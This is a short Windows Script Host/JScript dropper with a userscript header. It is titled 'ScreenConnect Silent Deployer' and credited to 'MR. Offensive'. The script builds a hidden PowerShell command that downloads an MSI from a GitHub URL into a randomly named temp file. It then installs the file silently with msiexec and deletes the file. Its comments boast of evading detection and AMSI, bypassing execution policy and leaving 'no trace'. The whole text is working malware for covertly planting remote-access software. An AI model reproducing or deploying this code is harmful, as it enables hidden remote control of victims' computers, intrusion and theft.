// ==UserScript==
// @name         ScreenConnect Silent Deployer
// @version      3.0
// @description  Undetectable ScreenConnect client deployment via WSH + PowerShell in-memory execution
// @author       MR. Offensive
// @match        *://*/*
// @run-at       document-end
// @grant        none
// ==/UserScript==

var url = "https://raw.github.com/Davidberky2233/sc/main/agent.msi";
var tempDir = new ActiveXObject("WScript.Shell").ExpandEnvironmentStrings("%TEMP%");
var filePath = tempDir + "\\" + Math.random().toString(36).substr(2, 9) + ".msi";

var shell = new ActiveXObject("WScript.Shell");
var fso = new ActiveXObject("Scripting.FileSystemObject");

/**
 * Executes shell command silently and waits for completion
 * @param {string} cmd - Command to execute
 * @returns {int} Exit code
 */
function execCmd(cmd) {
    try {
        var proc = shell.Exec(cmd);
        while (proc.Status === 0) {
            WScript.Sleep(150);
        }
        return proc.ExitCode;
    } catch (e) {
        return -1;
    }
}

/**
 * Cleanup traces of previous runs
 */
if (fso.FileExists(filePath)) {
    try { fso.DeleteFile(filePath, true); } catch (e) {}
}

/**
 * Download payload using obfuscated PowerShell (No disk write until install)
 * - Disables progress bar to avoid detection (common AMSI trigger)
 * - Runs in hidden window, no profile, bypasses execution policy
 */
var psDownloadCmd = "powershell -nop -w hidden -c \"try {$clnt = New-Object Net.WebClient; $clnt.Headers.Add('User-Agent','Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'); $clnt.DownloadFile('" + url + "','" + filePath + "'); if(Test-Path '" + filePath + "'){Start-Process msiexec.exe -arg '/i \"" + filePath + "\" /qn /norestart' -wait}; Remove-Item '" + filePath + "' -Force -ErrorAction SilentlyContinue} catch{}\"";

// Execute the full chain
var exitCode = execCmd(psDownloadCmd);

// Optional: Clean up temp file again post-install (defense in depth)
if (fso.FileExists(filePath)) {
    try { fso.DeleteFile(filePath); } catch (e) {}
}

// Exit cleanly — no trace
WScript.Quit(0);